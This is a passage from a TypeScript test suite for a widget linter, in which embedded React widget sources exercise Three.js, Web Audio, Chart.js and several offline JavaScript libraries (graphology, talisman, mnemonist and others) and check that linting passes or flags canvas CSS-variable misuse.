      source: `export default function App() {\n  let v = "fallback";\n  try { v = localStorage.getItem("k") || v; } catch {}\n  return <div className="gu-root">{v}</div>;\n}`,
    });
    expect(guarded.errors).toEqual([]);
    expect(guarded.ok).toBe(true);
  }, 60_000);

  test("optional chaining, nullish coalescing, numeric separators, and class fields pass Obscura lint cleanly", async () => {
    const src = `class Sim {
  step = 1_000;
  tick() { return this.step; }
}
export default function App(props: { best?: number }) {
  const [best, setBest] = useState(props.best ?? 0);
  const save = () => {
    const s = new Sim();
    const w = window?.innerWidth ?? 640;
    const next = s.tick() + w;
    setBest(next);
    window.indirectUi?.saveState?.({ best: next });
    (globalThis as any).indirectUi?.saveState?.({ best: next, ok: true });
    try { throw new Error("ignored"); } catch {}
  };
  return (
    <div className="gu-root">
      <span>es2022 ok {best}</span>
      <button className="gu-btn-primary" onClick={save}>Play</button>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-es2022", source: src });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("onFullscreen returns an unsubscribe function and deferred Escape respects game preventDefault", async () => {
    const src = `export default function App() {
  useEffect(() => {
    let calls = 0;
    const unsub = window.__gu.onFullscreen(() => { calls++; });
    if (typeof unsub !== "function") throw new Error("onFullscreen must return unsubscribe fn");
    unsub();
    // Simulate a widget handling Escape synchronously in fullscreen
    let escapePosted = false;
    const onMsg = (ev: MessageEvent) => { if (ev.data && ev.data.__gu === "escape") escapePosted = true; };
    window.addEventListener("message", onMsg);
    const onEsc = (ev: KeyboardEvent) => { if (ev.key === "Escape") ev.preventDefault(); };
    window.addEventListener("keydown", onEsc);
    window.postMessage({ __gu: "fullscreen", expanded: true }, "*");
    const t1 = setTimeout(() => {
      if (!window.__gu.isFullscreen) throw new Error("fullscreen message did not activate");
      window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", cancelable: true }));
    }, 20);
    const t2 = setTimeout(() => {
      if (calls !== 0) throw new Error("unsubscribed onFullscreen still fired");
      if (escapePosted) throw new Error("preventDefault'd Escape should not post escape exit");
    }, 60);
    return () => {
      clearTimeout(t1);
      clearTimeout(t2);
      window.removeEventListener("keydown", onEsc);
      window.removeEventListener("message", onMsg);
    };
  }, []);
  return <div className="gu-root">fs ok</div>;
}`;
    const res = await runWidgetLint({ id: "t-fs-esc", source: src });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("reconciler preserves DOM sibling order across state re-renders with component and fragment children", async () => {
    // Regression guard for the Studio Loft sidebar bug: a leading plain DOM
    // header followed by function components + a fragment must NEVER teleport
    // to the bottom of the container on state updates.
    const src = `import { useState, useEffect, Fragment } from "react";

function ChildA({ v }: { v: number }) {
  return <div data-item="A">A:{v}</div>;
}
function ChildB({ v, extra }: { v: number; extra: boolean }) {
  return (
    <Fragment>
      <div data-item="B1">B1:{v}</div>
      {extra ? <div data-item="B2">B2</div> : null}
    </Fragment>
  );
}

export default function App() {
  const [tick, setTick] = useState(0);
  useEffect(() => {
    const order = () =>
      Array.from(document.querySelectorAll("#panel [data-item]")).map((el) => el.getAttribute("data-item"));
    if (tick === 0) {
      if (order().join(",") !== "Header,A,B1,Footer") {
        throw new Error("initial order wrong: " + order().join(","));
      }
      setTick(1);
    } else if (tick === 1) {
      if (order().join(",") !== "Header,A,B1,B2,Footer") {
        throw new Error("rerender 1 order wrong: " + order().join(","));
      }
      setTick(2);
    } else if (tick === 2) {
      if (order().join(",") !== "Header,A,B1,Footer") {
        throw new Error("rerender 2 order wrong: " + order().join(","));
      }
    }
  }, [tick]);
  return (
    <div className="gu-root">
      <div id="panel" className="gu-panel">
        <div data-item="Header">ENVELOPE</div>
        <ChildA v={tick} />
        <ChildB v={tick} extra={tick === 1} />
        <div data-item="Footer">END</div>
      </div>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-reconciler-order", source: src });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("3D Kart/FPS primitives, pointerLock safety, Web Audio Analyser time-domain + nodes, touch probe, and saveState contract pass lint", async () => {
    const src = `import { useEffect, useRef } from "react";
import * as THREE from "three";

export default function App(props: { level?: number; gold?: number }) {
  const c2 = useRef<HTMLCanvasElement | null>(null);
  const c3 = useRef<HTMLCanvasElement | null>(null);
  useEffect(() => {
    // 1. Mobile touch detection without bare-global false positive
    const _touch = "ontouchstart" in window || (navigator.maxTouchPoints ?? 0) > 0;
    // 2. Canvas2D roundRect + raycaster ImageData buffer
    const ctx2 = c2.current!.getContext("2d")!;
    ctx2.beginPath();
    (ctx2 as any).roundRect(2, 2, 28, 28, 6);
    ctx2.stroke();
    const img = ctx2.createImageData(32, 32);
    new Uint32Array(img.data.buffer)[0] = 0xff22cc88;
    ctx2.putImageData(img, 0, 0);
    // 3. Sandboxed pointerLock degrades cleanly (never throws or rejects unhandled)
    const pl = c2.current!.requestPointerLock();
    if (pl && typeof (pl as any).then === "function") (pl as any).then(() => {});
    document.exitPointerLock();
    // 4. Web Audio synth + AnalyserNode time-domain + ConstantSource + ChannelSplitter/Merger
    const AC = window.AudioContext || (window as any).webkitAudioContext;
    const ac = new AC();
    const an = ac.createAnalyser();
    an.fftSize = 256;
    const byteTime = new Uint8Array(an.frequencyBinCount || 128);
    const floatTime = new Float32Array(an.frequencyBinCount || 128);
    an.getByteTimeDomainData(byteTime);
    an.getFloatTimeDomainData(floatTime);
    if (byteTime[0] !== 128) throw new Error("expected neutral byte time-domain fill");
    const cs = ac.createConstantSource();
    cs.offset.setValueAtTime(0.5, ac.currentTime);
    const split = ac.createChannelSplitter(2);
    const merge = ac.createChannelMerger(2);
    cs.connect(split);
    split.connect(merge);
    merge.connect(an).connect(ac.destination);
    // 5. 3D Kart & FPS Three.js primitives (CanvasTexture, TubeGeometry, ExtrudeGeometry, InstancedMesh, FogExp2, Sprite)
    const renderer = new THREE.WebGLRenderer({ canvas: c3.current!, antialias: true });
    renderer.shadowMap.enabled = true;
    renderer.setSize(320, 200, false);
    const scene = new THREE.Scene();
    scene.fog = new THREE.FogExp2(0x101828, 0.015);
    const cam = new THREE.PerspectiveCamera(65, 320 / 200, 0.1, 200);
    cam.position.set(0, 4, 10);
    const tex = new THREE.CanvasTexture(c2.current!);
    const curve = new THREE.CatmullRomCurve3([
      new THREE.Vector3(0, 0, 0),
      new THREE.Vector3(10, 0, 5),
      new THREE.Vector3(0, 0, 15),
      new THREE.Vector3(-10, 0, 5),
    ], true);
    scene.add(new THREE.Mesh(new THREE.TubeGeometry(curve, 24, 1.4, 8, true), new THREE.MeshStandardMaterial({ map: tex })));
    const shape = new THREE.Shape();
    shape.moveTo(0, 0); shape.lineTo(1, 0); shape.lineTo(1, 1); shape.closePath();
    scene.add(new THREE.Mesh(new THREE.ExtrudeGeometry(shape, { depth: 0.4, bevelEnabled: false }), new THREE.MeshStandardMaterial({ color: 0xff5522 })));
    const inst = new THREE.InstancedMesh(new THREE.BoxGeometry(0.5, 1, 0.5), new THREE.MeshStandardMaterial({ color: 0x22cc88 }), 8);
    const m = new THREE.Matrix4();
    for (let i = 0; i < 8; i++) { m.makeTranslation(i, 0, 0); inst.setMatrixAt(i, m); }
    inst.instanceMatrix.needsUpdate = true;
    scene.add(inst);
    scene.add(new THREE.Sprite(new THREE.SpriteMaterial({ map: tex })));
    scene.add(new THREE.HemisphereLight(0xffffff, 0x444444, 1.2));
    renderer.render(scene, cam);
    return () => {
      try { ac.close(); } catch {}
      tex.dispose();
      renderer.dispose();
    };
  }, []);
  const saveProgress = () => {
    const savedOk = window.indirectUi.saveState({ level: (props.level ?? 1) + 1, gold: (props.gold ?? 0) + 50, inv: ["blade"] });
    if (savedOk !== true) throw new Error("saveState should return true for valid object");
    if ((window.__gu.state as any).level !== 2 || (window.__gu.state as any).gold !== 50) {
      throw new Error("window.__gu.state was not updated by saveState");
    }
  };
  return (
    <div className="gu-game-stage">
      <canvas ref={c2} width={32} height={32} className="gu-canvas-interactive" />
      <canvas ref={c3} width={320} height={200} className="gu-canvas-interactive" />
      <div className="gu-touch-controls">
        <div className="gu-dpad">
          <button className="gu-touch-btn" type="button">W</button>
        </div>
        <button className="gu-btn-primary gu-touch-btn-primary gu-touch-btn-round" type="button" onClick={saveProgress}>GO</button>
      </div>
    </div>
  );
}`;
    const testCode = `import "widget";
if ((window.indirectUi.saveState as any)([1, 2]) !== false) throw new Error("saveState should reject arrays");
if (window.indirectUi.saveState({ huge: "x".repeat(70000) }) !== false) throw new Error("saveState should reject >64KB");
`;
    const res = await runWidgetLint({ id: "t-wave2-3d-save", source: src, state: '{"level": 1, "gold": 0}', test: testCode });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
    expect((res.notes || []).some((n) => n.includes("3D exercised"))).toBe(true);
  }, 60_000);

  test("Chart.js smooth curved line (Path2D.bezierCurveTo / quadraticCurveTo / ellipse / roundRect) and Canvas2D getTransform/reset pass lint", async () => {
    const src = `import { useEffect, useRef } from "react";
import Chart from "chart";

export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  useEffect(() => {
    const canvas = ref.current!;
    const ctx = canvas.getContext("2d")!;
    const m = ctx.getTransform();
    if (!m || typeof m.a !== "number") throw new Error("getTransform missing");
    const p = new Path2D();
    p.moveTo(0, 0);
    p.bezierCurveTo(10, 20, 30, 20, 40, 0);
    p.quadraticCurveTo(50, 10, 60, 0);
    p.arcTo(70, 0, 70, 10, 4);
    p.ellipse(20, 20, 10, 6, 0, 0, Math.PI * 2);
    p.roundRect(2, 2, 16, 12, 3);
    const chart = new Chart(canvas, {
      type: "line",
      data: {
        labels: ["M0", "M6", "M12", "M18", "M24"],
        datasets: [{ label: "ARR", data: [10, 22, 39, 55, 74], tension: 0.35, fill: true }],
      },
      options: { responsive: false, animation: false },
    });
    return () => chart.destroy();
  }, []);
  return <div className="gu-root"><canvas ref={ref} width={320} height={180} /></div>;
}`;
    const res = await runWidgetLint({ id: "t-chart-path2d", source: src });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("mnemonist offline bundle compiles, renders, and passes logic tests in lint browser", async () => {
    const src = `import { useMemo } from "react";
import {
  MinHeap, LRUCache, BitSet, BloomFilter, Trie, KDTree,
  StaticIntervalTree, SuffixArray, SymSpell, BKTree,
  StaticDisjointSet, set, levenshtein, damerauLevenshtein,
  inplaceQuickSort, inplaceInsertionSort, lowerBound,
} from "mnemonist";

export function runMnemonistSuite() {
  const heap = MinHeap.from([9, 1, 5, 2]);
  const top = heap.pop();
  const lru = new LRUCache(2);
  lru.set("a", 1); lru.set("b", 2); lru.set("c", 3);
  const bs = new BitSet(64);
  bs.set(5); bs.set(42);
  const bf = BloomFilter.from(["alpha", "beta"]);
  const trie = Trie.from(["path", "pathfinder", "pattern"]);
  const kd = KDTree.from([["p0", [0, 0]], ["p1", [3, 4]], ["p2", [10, 10]]], 2);
  const it = StaticIntervalTree.from([[0, 10], [5, 15], [20, 30]]);
  const sa = new SuffixArray("banana");
  const sym = SymSpell.from(["dijkstra", "astar", "kruskal"]);
  const bk = BKTree.from(["heap", "head", "heal", "tree"], levenshtein);
  const dsu = new StaticDisjointSet(4);
  dsu.union(0, 1); dsu.union(2, 3);
  const nums = new Float64Array([5, 2, 8, 1, 4]);
  inplaceQuickSort(nums, 0, nums.length);
  const arr = [4, 2, 3, 1];
  inplaceInsertionSort(arr, 0, arr.length);
  return {
    top,
    evictedA: !lru.has("a"),
    select2: bs.select(2),
    bloomHit: bf.test("alpha"),
    trieCount: trie.find("pat").length,
    nearest: kd.nearestNeighbor([2.8, 4.1]),
    overlapCount: it.intervalsContainingPoint(7).length,
    sa0: sa.array[0],
    symTop: sym.search("djikstra")[0]?.term,
    bkCount: bk.search(1, "heap").length,
    dsuDims: dsu.dimension,
    sortedFirst: nums[0],
    insFirst: arr[0],
    lb: lowerBound(nums, 4),
    jaccard: set.jaccard(new Set([1, 2]), new Set([2, 3])),
    dl: damerauLevenshtein("ab", "ba"),
  };
}

export default function App() {
  const stats = useMemo(() => runMnemonistSuite(), []);
  return (
    <div className="gu-root">
      <div className="gu-title">Mnemonist Ready</div>
      <div className="gu-kpi">
        <div className="gu-kpi-item">
          <span className="gu-kpi-label">Nearest</span>
          <span className="gu-kpi-value">{stats.nearest}</span>
        </div>
        <div className="gu-kpi-item">
          <span className="gu-kpi-label">Matches</span>
          <span className="gu-kpi-value">{stats.trieCount}</span>
        </div>
      </div>
    </div>
  );
}`;
    const testCode = `
import * as mod from "widget";
const r = mod.runMnemonistSuite();
if (r.top !== 1) throw new Error("heap: " + r.top);
if (!r.evictedA) throw new Error("lru");
if (r.select2 !== 42) throw new Error("bitset: " + r.select2);
if (!r.bloomHit) throw new Error("bloom");
if (r.trieCount !== 3) throw new Error("trie: " + r.trieCount);
if (r.nearest !== "p1") throw new Error("kdtree: " + r.nearest);
if (r.overlapCount !== 2) throw new Error("interval: " + r.overlapCount);
if (r.sa0 !== 5) throw new Error("sa: " + r.sa0);
if (r.symTop !== "dijkstra") throw new Error("symspell: " + r.symTop);
if (r.bkCount < 3) throw new Error("bktree: " + r.bkCount);
if (r.dsuDims !== 2) throw new Error("dsu: " + r.dsuDims);
if (r.sortedFirst !== 1 || r.insFirst !== 1 || r.lb !== 2) throw new Error("sort/bs");
if (Math.abs(r.jaccard - 1 / 3) > 1e-9 || r.dl !== 1) throw new Error("set/dl");
`;
    const res = await runWidgetLint({ id: "t-mnemonist", source: src, test: testCode });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("graphology + graphology-library offline bundle compiles, renders, and passes logic tests in lint browser", async () => {
    const src = `import { useMemo } from "react";
import Graph, {
  DirectedGraph,
  GraphError,
  NotFoundGraphError,
  from,
  generators,
  shortestPath,
  metrics,
  communitiesLouvain,
  layout,
  layoutForce,
  layoutForceAtlas2,
  layoutNoverlap,
  traversal,
  components,
  operators,
  gexf,
  graphml,
  svg,
} from "graphology";
import { simplePath, assertions, indices } from "graphology-library";

export function runGraphologySuite() {
  const g = generators.social.karateClub(Graph);
  const path = shortestPath.dijkstra.bidirectional(g, "0", "33");
  const pr = metrics.centrality.pagerank(g);
  const communities = communitiesLouvain(g);
  const communityCount = new Set(Object.values(communities)).size;

  layout.circular.assign(g);
  layoutForceAtlas2.assign(g, { iterations: 15, settings: layoutForceAtlas2.inferSettings(g) });
  layoutForce.assign(g, { maxIterations: 10 });
  layoutNoverlap.assign(g, { maxIterations: 10 });

  const visited: string[] = [];
  traversal.bfs(g, (node) => { visited.push(node); });

  const ccCount = components.countConnectedComponents(g);
  const sub = operators.subgraph(g, ["0", "1", "2", "3"]);

  const dg = new DirectedGraph();
  dg.addNode("a"); dg.addNode("b"); dg.addNode("c");
  dg.addEdge("a", "b"); dg.addEdge("b", "c"); dg.addEdge("a", "c");
  const allPaths = simplePath.allSimplePaths(dg, "a", "c");
  const nbrIdx = new indices.NeighborhoodIndex(dg);
  const bfsQueue = new indices.BFSQueue(dg);
  bfsQueue.push("a");
  const bfsFirst = bfsQueue.shift();
  const fromClone = from(sub.export());

  const gexfXml = gexf.write(sub);
  const parsed = gexf.parse(Graph, gexfXml);
  // Unbound viz: prefix triggers Blink DOMParser <parsererror> + truncation;
  // fallback parser must recover all nodes/edges, viz:position, and case-insensitive attrs.
  const fallbackGexf = gexf.parse(
    Graph,
    '<?xml version="1.0" encoding="UTF-8"?><gexf version="1.2"><meta lastModifiedDate="2026-01-01"><creator>indirect</creator></meta><graph defaultEdgeType="directed"><nodes><node id="a" label="A"><viz:position x="12" y="34"/></node><node id="b" label="B"/></nodes><edges><edge id="e0" source="a" target="b"/></edges></graph></gexf>',
  );
  const gml = graphml.parse(
    Graph,
    '<?xml version="1.0" encoding="UTF-8"?><graphml><graph edgedefault="directed"><node id="n0"/><node id="n1"/><edge source="n0" target="n1"/></graph></graphml>',
  );
  const svgMarkup = svg(sub, { width: 320, height: 240 });

  let errMatchesBase = false;
  try {
    dg.dropNode("missing-node");
  } catch (err) {
    errMatchesBase = err instanceof GraphError && err instanceof NotFoundGraphError;
  }

  return {
    order: g.order,
    size: g.size,
    pathLen: path ? path.length : 0,
    pagerankSum: Object.values(pr).reduce((a, b) => a + b, 0),
    communityCount,
    visitedCount: visited.length,
    ccCount,
    subOrder: sub.order,
    allPathsCount: allPaths.length,
    indicesNodeCount: nbrIdx.nodes.length,
    bfsFirst,
    fromCloneOrder: fromClone.order,
    isGraphValid: assertions.isGraph(g),
    parsedOrder: parsed.order,
    fallbackOrder: fallbackGexf.order,
    fallbackSize: fallbackGexf.size,
    fallbackType: fallbackGexf.type,
    fallbackX: fallbackGexf.getNodeAttribute("a", "x"),
    fallbackY: fallbackGexf.getNodeAttribute("a", "y"),
    fallbackDate: fallbackGexf.getAttribute("lastModifiedDate"),
    gmlOrder: gml.order,
    gmlSize: gml.size,
    hasSvgRoot: svgMarkup.includes("<svg"),
    errMatchesBase,
    xFinite: Number.isFinite(g.getNodeAttribute("0", "x")),
  };
}

export default function App() {
  const stats = useMemo(() => runGraphologySuite(), []);
  return (
    <div className="gu-root">
      <div className="gu-title">Graphology Ready</div>
      <div className="gu-kpi">
        <div className="gu-kpi-item">
          <span className="gu-kpi-label">Nodes</span>
          <span className="gu-kpi-value">{stats.order}</span>
        </div>
        <div className="gu-kpi-item">
          <span className="gu-kpi-label">Communities</span>
          <span className="gu-kpi-value">{stats.communityCount}</span>
        </div>
      </div>
    </div>
  );
}`;
    const testCode = `
import * as mod from "widget";
const r = mod.runGraphologySuite();
if (r.order !== 34 || r.size !== 78) throw new Error("karateClub: " + r.order + "/" + r.size);
if (r.pathLen < 2) throw new Error("dijkstra: " + r.pathLen);
if (Math.abs(r.pagerankSum - 1) > 0.05) throw new Error("pagerank sum: " + r.pagerankSum);
if (r.communityCount < 2) throw new Error("louvain: " + r.communityCount);
if (r.visitedCount !== 34) throw new Error("bfs: " + r.visitedCount);
if (r.ccCount !== 1) throw new Error("components: " + r.ccCount);
if (r.subOrder !== 4) throw new Error("subgraph: " + r.subOrder);
if (r.allPathsCount !== 2) throw new Error("simplePath: " + r.allPathsCount);
if (r.indicesNodeCount !== 3 || r.bfsFirst !== "a") throw new Error("indices: " + r.indicesNodeCount + "/" + r.bfsFirst);
if (r.fromCloneOrder !== 4) throw new Error("from: " + r.fromCloneOrder);
if (!r.isGraphValid) throw new Error("assertions.isGraph");
if (r.parsedOrder !== 4) throw new Error("gexf roundtrip: " + r.parsedOrder);
if (r.fallbackOrder !== 2 || r.fallbackSize !== 1 || r.fallbackType !== "directed") throw new Error("gexf parsererror fallback: " + r.fallbackOrder + "/" + r.fallbackSize + "/" + r.fallbackType);
if (r.fallbackX !== 12 || r.fallbackY !== 34 || r.fallbackDate !== "2026-01-01") throw new Error("gexf fallback attrs: " + r.fallbackX + "/" + r.fallbackY + "/" + r.fallbackDate);
if (r.gmlOrder !== 2 || r.gmlSize !== 1) throw new Error("graphml parse: " + r.gmlOrder + "/" + r.gmlSize);
if (!r.hasSvgRoot) throw new Error("svg render");
if (!r.errMatchesBase) throw new Error("GraphError instanceof");
if (!r.xFinite) throw new Error("layout coords not finite");
`;
    const res = await runWidgetLint({ id: "t-graphology", source: src, test: testCode });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("talisman offline bundle compiles, renders, and passes logic tests in lint browser", async () => {
    const src = `import { useMemo } from "react";
import {
  metrics,
  phonetics,
  stemmers,
  tokenizers,
  clustering,
  keyers,
  keywordExtraction,
  hash,
  levenshtein,
  damerauLevenshtein,
  jaroWinkler,
  soundex,
  doubleMetaphone,
  porter,
  fingerprint,
  normalize,
  bigrams,
  trigrams,
  crc32,
} from "talisman";

export function runTalismanSuite() {
  const lev = levenshtein("kitten", "sitting");
  const dl = damerauLevenshtein("ca", "abc");
  const jw = jaroWinkler("martha", "marhta");
  const diceScore = metrics.dice("night", "nacht");
  const jaccardScore = metrics.jaccard(["a", "b", "c"], ["b", "c", "d"]);
  const cosScore = metrics.cosine([1, 0, 1], [1, 0, 1]);
  const siftDist = metrics.sift4("kitten", "sitting");
  const roSim = metrics.ratcliffObershelp.similarity("abxcd", "abcd");

  const sdx = soundex("Robert");
  const dmeta = doubleMetaphone("Smith");
  const nys = phonetics.nysiis("Knuth");
  const meta = phonetics.metaphone("Thompson");
  const col = phonetics.cologne("Müller");

  const pStem = porter("running");
  const lStem = stemmers.lancaster("maximum");

  const bigramsList = bigrams("abcd");
  const trigramsList = trigrams("abcd");
  const normalized = normalize("Café");
  const hasAbstractClustering = typeof clustering.AbstractClustering === "function" && clustering.AbstractClustering === clustering.abstract;
  const wordTokens = tokenizers.words("Hello, fuzzy world!");
  const sentTokens = tokenizers.sentences("First sentence. Second sentence!");

  const clusters = clustering.keyCollision(
    { key: keyers.fingerprint },
    ["Tom Cruise", "Cruise, Tom", "Jane Doe"],
  );
  const fp = fingerprint("Tom Cruise, Jr.");
  const extract = keywordExtraction.rake({ stopwords: ["the", "and", "of", "in", "a", "for", "with", "to"] });
  const rakeDoc = tokenizers
    .sentences(
      "Graph theory studies complex networks and shortest paths. Force directed layout improves cluster visibility in social graphs. Community detection finds dense subgraphs and modular structure.",
    )
    .map((s) => tokenizers.words.treebank(s.toLowerCase()));
  const kws = extract(rakeDoc);
  const sum32 = hash.crc32("talisman");
  const sum32Top = crc32("talisman");

  return {
    lev,
    dl,
    jw,
    diceScore,
    jaccardScore,
    cosScore,
    siftDist,
    roSim,
    sdx,
    dmeta0: dmeta[0],
    nys,
    meta,
    col,
    pStem,
    lStem,
    bigramsCount: bigramsList.length,
    trigramsCount: trigramsList.length,
    normalized,
    hasAbstractClustering,
    wordCount: wordTokens.length,
    sentCount: sentTokens.length,
    clusterCount: clusters.length,
    fp,
    kwCount: kws.length,
    crcMatch: sum32 === sum32Top && sum32 > 0,
  };
}

export default function App() {
  const stats = useMemo(() => runTalismanSuite(), []);
  return (
    <div className="gu-root">
      <div className="gu-title">Talisman Ready</div>
      <div className="gu-kpi">
        <div className="gu-kpi-item">
          <span className="gu-kpi-label">Soundex</span>
          <span className="gu-kpi-value">{stats.sdx}</span>
        </div>
        <div className="gu-kpi-item">
          <span className="gu-kpi-label">Levenshtein</span>
          <span className="gu-kpi-value">{stats.lev}</span>
        </div>
      </div>
    </div>
  );
}`;
    const testCode = `
import * as mod from "widget";
const r = mod.runTalismanSuite();
if (r.lev !== 3 || r.dl !== 3) throw new Error("edit distances: " + r.lev + "/" + r.dl);
if (!(r.jw > 0.95 && r.jw <= 1)) throw new Error("jaroWinkler: " + r.jw);
if (!(r.diceScore > 0.2 && r.diceScore < 0.3)) throw new Error("dice: " + r.diceScore);
if (Math.abs(r.jaccardScore - 0.5) > 1e-9) throw new Error("jaccard: " + r.jaccardScore);
if (Math.abs(r.cosScore - 1) > 1e-9) throw new Error("cosine: " + r.cosScore);
if (r.siftDist !== 3) throw new Error("sift4: " + r.siftDist);
if (!(r.roSim > 0.85)) throw new Error("ratcliffObershelp: " + r.roSim);
if (r.sdx !== "R163") throw new Error("soundex: " + r.sdx);
if (r.dmeta0 !== "SM0") throw new Error("doubleMetaphone: " + r.dmeta0);
if (r.nys !== "NNAT") throw new Error("nysiis: " + r.nys);
if (r.meta !== "0MPSN") throw new Error("metaphone: " + r.meta);
if (r.col !== "657") throw new Error("cologne: " + r.col);
if (r.pStem !== "run" || r.lStem !== "maxim") throw new Error("stemmers: " + r.pStem + "/" + r.lStem);
if (r.bigramsCount !== 3 || r.trigramsCount !== 2 || r.wordCount !== 3 || r.sentCount !== 2) throw new Error("tokenizers");
if (r.normalized !== "cafe") throw new Error("normalize: " + r.normalized);
if (!r.hasAbstractClustering) throw new Error("AbstractClustering alias");
if (r.clusterCount !== 1) throw new Error("clustering: " + r.clusterCount);
if (r.fp !== "cruise jr tom") throw new Error("fingerprint: " + r.fp);
if (r.kwCount < 1) throw new Error("rake: " + r.kwCount);
if (!r.crcMatch) throw new Error("crc32");
`;
    const res = await runWidgetLint({ id: "t-talisman", source: src, test: testCode });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("obliterator and pandemonium offline bundles compile, render, and pass logic tests in lint browser", async () => {
    const src = `import { useMemo } from "react";
import {
  range,
  chain,
  map,
  filter,
  take,
  consume,
  combinations,
  permutations,
  powerSet,
} from "obliterator";
import {
  choice,
  createWeightedChoice,
  shuffle,
  sample,
  reservoirSample,
  createRandom,
  randomInt,
  random,
  randomTypedInts,
  randomTypedFloats,
  FisherYatesPermutation,
} from "pandemonium";

export function runIterAndRandSuite() {
  const evens = take(
    map(
      filter(chain(range(0, 6), range(6, 12)), (x: number) => x % 2 === 0),
      (x: number) => x * 10,
    ),
    4,
  );
  let consumed = 0;
  consume(map(range(5), () => { consumed++; }));
  const comboCount = take(combinations(["a", "b", "c", "d"], 2)).length;
  const permCount = take(permutations(["a", "b", "c"], 2)).length;
  const psetCount = take(powerSet(["a", "b", "c"])).length;

  let seed = 1234567;
  const lcg = () => {
    seed = (seed * 1664525 + 1013904223) >>> 0;
    return seed / 0x100000000;
  };
  const detRandom = createRandom(lcg);
  const detVal = detRandom(10, 20);
  const rInt = randomInt(1, 5);
  const rBase = random(1, 5);
  const picked = choice(["alpha", "beta", "gamma"]);
  const wPicked = createWeightedChoice({ rng: lcg, getWeight: (x: { id: string; w: number }) => x.w })([
    { id: "tiny", w: 0 },
    { id: "heavy", w: 100 },
  ]);
  const intArr = new Int32Array(12);
  const intFilled = randomTypedInts(intArr, 5, 10, lcg);
  const typedIntsOk =
    intFilled === intArr &&
    Array.from(intFilled).every((v) => Number.isInteger(v) && v >= 5 && v <= 10);
  const floatArr = new Float64Array(12);
  const floatFilled = randomTypedFloats(floatArr, -2.5, 3.5, lcg);
  const typedFloatsOk =
    floatFilled === floatArr &&
    Array.from(floatFilled).every((v) => Number.isFinite(v) && v >= -2.5 && v < 3.5);
  const shuffled = shuffle([1, 2, 3, 4, 5]);
  const sampled = sample(3, [10, 20, 30, 40, 50, 60]);
  const resSampled = reservoirSample(2, [10, 20, 30, 40, 50]);
  const fy = new FisherYatesPermutation(4, lcg);
  const fySeq = [fy.permute(), fy.permute(), fy.permute(), fy.permute()];

  return {
    evens,
    consumed,
    comboCount,
    permCount,
    psetCount,
    detVal,
    rInt,
    rBase,
    picked,
    wPickedId: wPicked.id,
    typedIntsOk,
    typedFloatsOk,
    shuffledLen: shuffled.length,
    sampledLen: sampled.length,
    resSampledLen: resSampled.length,
    fyUnique: new Set(fySeq).size,
  };
}

export default function App() {
  const stats = useMemo(() => runIterAndRandSuite(), []);
  return (
    <div className="gu-root">
      <div className="gu-title">Obliterator + Pandemonium Ready</div>
      <div className="gu-kpi">
        <div className="gu-kpi-item">
          <span className="gu-kpi-label">Combinations</span>
          <span className="gu-kpi-value">{stats.comboCount}</span>
        </div>
        <div className="gu-kpi-item">
          <span className="gu-kpi-label">Picked</span>
          <span className="gu-kpi-value">{stats.picked}</span>
        </div>
      </div>
    </div>
  );
}`;
    const testCode = `
import * as mod from "widget";
const r = mod.runIterAndRandSuite();
if (r.evens.join(",") !== "0,20,40,60") throw new Error("evens: " + r.evens);
if (r.consumed !== 5) throw new Error("consume: " + r.consumed);
if (r.comboCount !== 6) throw new Error("combinations: " + r.comboCount);
if (r.permCount !== 6) throw new Error("permutations: " + r.permCount);
if (r.psetCount !== 8) throw new Error("powerSet: " + r.psetCount);
if (r.detVal < 10 || r.detVal > 20) throw new Error("createRandom: " + r.detVal);
if (r.rInt < 1 || r.rInt > 5 || r.rBase < 1 || r.rBase > 5) throw new Error("randomInt/random");
if (!["alpha", "beta", "gamma"].includes(r.picked)) throw new Error("choice: " + r.picked);
if (r.wPickedId !== "heavy") throw new Error("weightedChoice: " + r.wPickedId);
if (!r.typedIntsOk) throw new Error("randomTypedInts");
if (!r.typedFloatsOk) throw new Error("randomTypedFloats");
if (r.shuffledLen !== 5) throw new Error("shuffle: " + r.shuffledLen);
if (r.sampledLen !== 3 || r.resSampledLen !== 2) throw new Error("sample/reservoir");
if (r.fyUnique !== 4) throw new Error("FisherYatesPermutation: " + r.fyUnique);
`;
    const res = await runWidgetLint({ id: "t-obl-pand", source: src, test: testCode });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("static Canvas 2D / Chart.js var(--...) check fails lint with original line frame and ignores JSX/SVG", async () => {
    const badCanvas = `import { useEffect, useRef } from "react";
export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  const draw = () => {
    const ctx = ref.current?.getContext("2d");
    if (!ctx) return;
    const g = ctx.createLinearGradient(0, 0, 100, 0);
    g.addColorStop(0, "var(--gu-brand)");
    ctx.fillStyle = "var(--gu-text)";
  };
  return <div className="gu-root"><canvas ref={ref} width={100} height={60} /><button onClick={draw}>Draw</button></div>;
}`;
    const badRes = await runWidgetLint({ id: "t-canvas-var", source: badCanvas });
    expect(badRes.ok).toBe(false);
    const auditErrs = badRes.errors.filter((e) => e.phase === "audit");
    expect(auditErrs.length).toBe(2);
    expect(auditErrs[0].line).toBe(8);
    expect(auditErrs[0].message).toContain("var(--gu-brand)");
    expect(auditErrs[0].message).toContain("getComputedStyle");
    expect(auditErrs[0].message).toContain("8 |");
    expect(auditErrs[1].line).toBe(9);
    expect(auditErrs[1].message).toContain("var(--gu-text)");

    const okCss = `export default function App() {
  return (
    <div className="gu-root" style={{ color: "var(--gu-text)", backgroundColor: "var(--gu-bg)" }}>
      <style>{\`.x { border-color: var(--gu-line); }\`}</style>
      <svg width="24" height="24"><circle cx="12" cy="12" r="8" fill="var(--gu-brand)" /></svg>
    </div>
  );
}`;
